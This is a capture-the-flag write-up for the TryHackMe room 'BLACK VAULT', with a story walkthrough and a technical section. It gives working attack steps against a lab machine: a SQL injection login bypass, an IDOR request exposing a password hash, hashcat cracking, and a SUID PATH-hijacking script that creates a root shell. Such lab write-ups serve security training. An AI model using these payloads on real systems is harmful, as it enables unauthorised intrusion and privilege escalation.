# BLACK VAULT — TryHackMe Writeup & Walkthrough (Hard)

![BLACK VAULT — TryHackMe room banner](bannerWalkthrough.webp)

> **Official guide for the [BLACK VAULT](https://tryhackme.com/room/black-vault) room on TryHackMe** — a Hard web + Linux privilege-escalation challenge. **Part 1** is the story walkthrough: start the machine, walk the sites and live the narrative. **Part 2** is the technical write-up: every command, real captured output and the location of every flag. Written by **amirdecoder**.

**Author:** amirdecoder · **Room:** [BLACK VAULT](https://tryhackme.com/room/black-vault) · **Difficulty:** Hard · **Time:** ~180 min · **Category:** Web / Privilege Escalation

| | |
|---|---|
| **Room** | [BLACK VAULT — TryHackMe](https://tryhackme.com/room/black-vault) |
| **Attack surface** | Web (nginx + Flask), SSH, SUID binary |
| **Skills** | SQL injection, IDOR, hashcat, Linux enum, SUID PATH hijacking, OpenSSL |
| **Flags** | 2 standard + 1 bonus |

---

## Part 1 — Story Walkthrough

*Turn the machine on, open the sites, and let the story come to you. Commands are minimal here on purpose — Part 2 has the full technical detail.*

### 1. Start the machine

Press **Start Machine** on the room page and wait for the state to turn green. Copy `MACHINE_IP`. From your attack box:

```bash
ping -c 2 $T
```

The target answers. You are in.

### 2. The front door — `http://$T/`

Open the site in your browser. This is BLACK VAULT's front: a logo, **"PRIVATE NETWORK / RESTRICTED ACCESS"**, a live status dot and the last system synchronization clock. An invitation-only underground exchange that lost its founder six months ago — and an anonymous client who just hired you to recover the original archive.

> *"Find GHOST. Find the original contract. Do not trust anyone inside."*

### 3. `robots.txt` — the site tells on itself

```bash
curl -s http://$T/robots.txt
```

```
User-agent: *
Disallow: /archive/
Disallow: /dead-drop/
Disallow: /dashboard

# legacy paths retained for archive migration - ticket #0317
Disallow: /admin/
```

Three hidden paths and a mysterious ticket number **#0317**. The word `legacy` keeps showing up — whatever happened here, the old system was never fully torn down.

### 4. `/archive` — the story of the vault

Open `http://$T/archive`. This is the narrative heart of the room: the founding record of BLACK VAULT (founded 2019-03-17), ledgers **removed by administration**, GHOST's quote, and a protocol note pointing at an emergency distribution mirror that was **never taken down**: `/dead-drop/` — ticket **#0317**.

Read it slowly. Everything you need to understand the ending is here.

### 5. `/status` — the nightly rhythm

```bash
curl -s http://$T/status
```

You see `backup-daemon: 02:27 daily`, `api revision 2.4.1 (legacy routes enabled)` and `legacy endpoints: /api/receipts/<id>`. The minutes are always **:27**. Remember that number.

### 6. `/dead-drop/` — the door administration forgot

```bash
curl -s http://$T/dead-drop/
```

**403** — "Directory listing disabled by order of management." The directory exists; the files just have to be named. Two more doors appear in content discovery: `/login` and `/dashboard`.

This is the shortcut route. **Save it or take it now** — either way, the story rewards you for finding it: GHOST left three files (`manifest.txt`, `shift.log`, `recovery.note`) that reconstruct the night courier's password, ending with:

> *If the vault opens for you: find the original contract. Then decide who you are really working for. — G*

*(The full shortcut solution is in Part 2, section 6.)*

### 7. `/login` — the front is fake

Visit `http://$T/login` and try normal credentials. Rejected: `Authentication failed. Invalid credentials or inactive account.`

The login is old and careless — it concatenates your username straight into SQL. Enter `' OR '1'='1' -- -` as the username and any password:

```
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: session=eyJ1aWQiOjEsInVzZXJuYW1lIjoic3RyYXkifQ...
```

You are in — as **`stray`**, an ordinary member. Not admin. Not root. Just a session. (Why member and not admin? Part 2 explains the deterministic `ORDER BY id ASC`.)

### 8. `/dashboard` — what the members knew

The dashboard shows your profile, the announcement and your transactions:

> **INTERNAL REMINDER** — Courier records are now handled through the updated transaction API. Legacy account permissions have not yet been reviewed.

The market page lists four listings (MKT-0117 … MKT-0155) and an escrow line that references **TX-1042** directly. Two breadcrumbs, pointing at the same place.

### 9. `/api/receipts/1042` — another member's secret

```bash
curl -s -b cookies.txt http://$T/api/receipts/1042
```

The endpoint never checks that the record belongs to you. Record 1042 is `vault_admin`'s courier settlement: a **SHA-256 hash**, a wordlist reference (`/static/wordlists/night-shift.txt`) and the note *"Legacy delivery system. Hash never rotated after migration."*

The hash, the algorithm and the wordlist are all served by the target itself:

```bash
hashcat -m 1400 hash.txt night-shift.txt --quiet --potfile-disable
# 8c8274bd58f23fbfcc029f43aa2259a6561efdfe8eed0bb1a72548124d23d392:NightCourier!27
```

**`NightCourier!27`** — the night courier's password, assembled from the site's own leftovers.

### 10. SSH — the story becomes your shell

```bash
ssh courier@MACHINE_IP          # password: NightCourier!27
cat /home/courier/user.txt
```

```
THM{example_flag}
```

The worried night courier left `notes.txt` flagging the unrotated hash — twice, ignored. The full application source sits in `/opt/black-vault/`. And every night at **02:27**, a root cron runs `/usr/local/bin/vault-backup`.

### 11. The vault door — SUID + PATH

`vault-backup` is SUID root, and its source is shipped with the app. It calls `execvp("tar", ...)` — resolving `tar` through **your** PATH after it has already become root. Plant a fake `tar`, trigger the backup, get a root shell:

```bash
mkdir -p ~/bin
printf '#!/bin/bash -p\ncp /bin/bash /tmp/vaultshell\nchmod 4755 /tmp/vaultshell\n' > ~/bin/tar
chmod +x ~/bin/tar
PATH="$HOME/bin:$PATH" /usr/local/bin/vault-backup
/tmp/vaultshell -p -c 'id; cat /root/root.txt'
```

```
uid=1002(courier) gid=1002(courier) euid=0(root) groups=1002(courier)
THM{example_flag}
```

### 12. THE ORIGINAL SIN — the ending

In `/root/black_vault/` the truth waits: `identity.txt` (codename **GHOST**, vault-id **BV-0317**), `transaction_0317.log` (auth-phrase **never-built-to-protect**) and `last_message.txt` (the key format: `codename:vault-id:auth-phrase`, all lowercase). Decrypt the sealed contract:

```bash
openssl enc -aes-256-cbc -d -pbkdf2 -iter 100000 -md sha256 -nosalt \
  -pass pass:'ghost:bv-0317:never-built-to-protect' \
  -in /root/black_vault/the_original_contract.enc -out /root/black_vault/contract.txt
tail -3 /root/black_vault/contract.txt
```

```
They read clause 9. They signed anyway.

THE ORIGINAL SIN: THM{example_flag}
```

**The twist:** GHOST was the founder, not a victim. The Review Desk sold client manifests, Administration disabled the auditors — and the anonymous client who hired you is one of the signatories. GHOST pointed you at the vault on purpose: *"You were never hired. You were pointed."*

> **Did I infiltrate BLACK VAULT, or did someone inside deliberately lead me there?**

---

## Part 2 — Technical Writeup

![BLACK VAULT — technical writeup section](banner.webp)

*Full commands and real captured output from the verification run. Every output block below is a real capture — nothing is invented.*

### 1. Overview

```bash
nmap -sC -sV -oA blackvault/nmap-all $T
```

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu-3ubuntu0.18 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
```

Only two services: SSH is the payoff, the web app is the surface.

### 2. HTTP enumeration

```bash
curl -s http://$T/robots.txt
gobuster dir -u http://$T -w /usr/share/wordlists/dirb/common.txt -o blackvault/gobuster.txt -q
```

```
/login           Status: 200
/archive         Status: 200
/status          Status: 200
/dead-drop       Status: 308
/robots.txt      Status: 200
```

- `/dead-drop` answers **308** because the directory exists — that is the tell.
- `/status` reveals `backup-daemon: 02:27 daily`, `api revision 2.4.1 (legacy routes enabled)` and `legacy endpoints: /api/receipts/<id>`.

### 3. Authentication bypass — SQL injection

Source at `/opt/black-vault/app/app.py` (read it after SSH, or infer from behaviour):

```python
query = ("SELECT id, username, display_name, role FROM users "
         f"WHERE username = '{username}' AND password_hash = '{pw_hash}' "
         "AND status = 'active' ORDER BY id ASC LIMIT 1")
```

The password is hashed first — the **username** is raw:

```bash
curl -s -c cookies.txt -d "username=' OR '1'='1' -- -&password=x" \
  -o /dev/null -w '%{http_code}\n' http://$T/login
```

```
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: session=eyJ1aWQiOjEsInVzZXJuYW1lIjoic3RyYXkifQ...
```

**Why member and not admin:** the tautology matches every active row, `ORDER BY id ASC` keeps it deterministic, and user id=1 (`stray`) is an ordinary member. You get a session — not a shell.

### 4. IDOR — reading another user's receipt

```bash
curl -s -b cookies.txt http://$T/api/receipts/1042
```

```json
{"amount":"0.00 BTC","courier_account":"courier",
 "created_at":"2026-08-14T02:27:00Z","hash_algo":"sha256","id":1042,
 "item":"Courier Settlement - Legacy Delivery System",
 "note":"Legacy delivery system. Hash never rotated after migration.",
 "owner":"vault_admin",
 "password_hash":"8c8274bd58f23fbfcc029f43aa2259a6561efdfe8eed0bb1a72548124d23d392",
 "status":"closed","type":"courier_settlement",
 "wordlist_ref":"/static/wordlists/night-shift.txt"}
```

**Vulnerability:** insecure direct object reference — the endpoint fetches by id and never compares `owner` to your session.

### 5. Hash cracking (self-contained)

```bash
curl -s -b cookies.txt http://$T/api/receipts/1042 | jq -r .password_hash > hash.txt
curl -s http://$T/static/wordlists/night-shift.txt > night-shift.txt

hashcat -m 1400 hash.txt night-shift.txt --quiet --potfile-disable
# or: john --format=raw-sha256 --wordlist=night-shift.txt hash.txt
```

```
8c8274bd58f23fbfcc029f43aa2259a6561efdfe8eed0bb1a72548124d23d392:NightCourier!27
```

The hash, the algorithm and the wordlist are all served by the target — no external rockyou dependency.

### 6. Alternate route — the dead-drop shortcut

`/dead-drop/` answers 403 (listing disabled) but the three files are named in `manifest.txt`:

```bash
for f in manifest.txt shift.log recovery.note; do
  echo "===== $f ====="; curl -s http://$T/dead-drop/$f; done
```

- `shift.log` → `shift=Night`, `walker=courier`, minutes always **:27**
- `recovery.note` → `FORMAT: [SHIFT][WALKER]![NUMBER]`

```
Night + Courier + ! + 27  →  NightCourier!27
```

The shortcut bypasses steps 3–5 (SQLi → dashboard → IDOR → crack) and converges at the courier shell.

### 7. User flag over SSH

```bash
ssh courier@MACHINE_IP          # password: NightCourier!27
cat /home/courier/user.txt
```

```
uid=1002(courier) gid=1002(courier) groups=1002(courier)
THM{example_flag}
```

**Chain so far:** SQLi → session → IDOR → hash → wordlist → credentials → shell.

### 8. Enumeration

```bash
id; hostname; ls -la ~
cat ~/notes.txt
ls -la /usr/local/bin/
cat /etc/cron.d/vault-backup
find / -perm -4000 -type f 2>/dev/null
```

```
$ ls -la /usr/local/bin/
-rwxr-xr-x  1 root root   208 ... flask
-rwxr-xr-x  1 root root   217 ... gunicorn
-rwsr-xr-x  1 root root 16464 ... vault-backup

$ cat /etc/cron.d/vault-backup
# BLACK VAULT nightly backup — set by administration, do not modify.
27 2 * * * root /usr/local/bin/vault-backup >> /var/log/vault-backup.log 2>&1
```

Exactly one non-standard SUID binary: **`/usr/local/bin/vault-backup`**, running as root every night at **02:27**.

### 9. SUID + PATH hijacking → root

Source at `/opt/black-vault/system/vault-backup.c`:

```c
if (setuid(0) != 0) { ... }        /* we are SUID root */
...
char *tar_argv[] = { "tar", "czf", outfile, "-C", DATA_DIR, ".", NULL };
execvp("tar", tar_argv);           /* INTENTIONAL FLAW: PATH lookup */
```

`execvp` resolves `tar` through the **caller's** PATH after the binary has normalised uid/euid to 0:

```bash
mkdir -p ~/bin
cat > ~/bin/tar <<'EOF'
#!/bin/bash -p
cp /bin/bash /tmp/vaultshell
chmod 4755 /tmp/vaultshell
EOF
chmod +x ~/bin/tar

PATH="$HOME/bin:$PATH" /usr/local/bin/vault-backup
ls -l /tmp/vaultshell
```

```
[vault-backup] secure backup starting
[vault-backup] source:  /opt/black-vault/data
[vault-backup] target:  /var/backups/vault-20261203.tar.gz

-rwsr-xr-x 1 root root 1396520 Dec  3 01:45 /tmp/vaultshell
```

`bash -p` stops the SUID shell from dropping the inherited euid.

### 10. Root flag

```bash
/tmp/vaultshell -p -c 'id; cat /root/root.txt'
```

```
uid=1002(courier) gid=1002(courier) euid=0(root) groups=1002(courier)
THM{example_flag}
```

### 11. Bonus — THE ORIGINAL SIN

```bash
cat /root/black_vault/identity.txt
cat /root/black_vault/transaction_0317.log
cat /root/black_vault/last_message.txt
```

- `identity.txt` → `codename: GHOST`, `vault-id: BV-0317`
- `transaction_0317.log` → `auth-phrase: never-built-to-protect`
- `last_message.txt` → key format `codename:vault-id:auth-phrase` (all lowercase)

```bash
openssl enc -aes-256-cbc -d -pbkdf2 -iter 100000 -md sha256 -nosalt \
  -pass pass:'ghost:bv-0317:never-built-to-protect' \
  -in /root/black_vault/the_original_contract.enc \
  -out /root/black_vault/contract.txt

tail -3 /root/black_vault/contract.txt
```

```
They read clause 9. They signed anyway.

THE ORIGINAL SIN: THM{example_flag}
```

### Flags summary

| Flag | Location |
|---|---|
| `THM{example_flag}` | `/home/courier/user.txt` |
| `THM{example_flag}` | `/root/root.txt` |
| `THM{example_flag}` | decrypted contract (bonus) |

### Vulnerability chain

**SQL injection (auth bypass) → session hijack → IDOR → SHA-256 hash + hosted wordlist → credentials → SSH → SUID binary with PATH lookup → root → AES-256 bonus file.**

---

*Write-up by **amirdecoder** for the [BLACK VAULT room on TryHackMe](https://tryhackme.com/room/black-vault).*
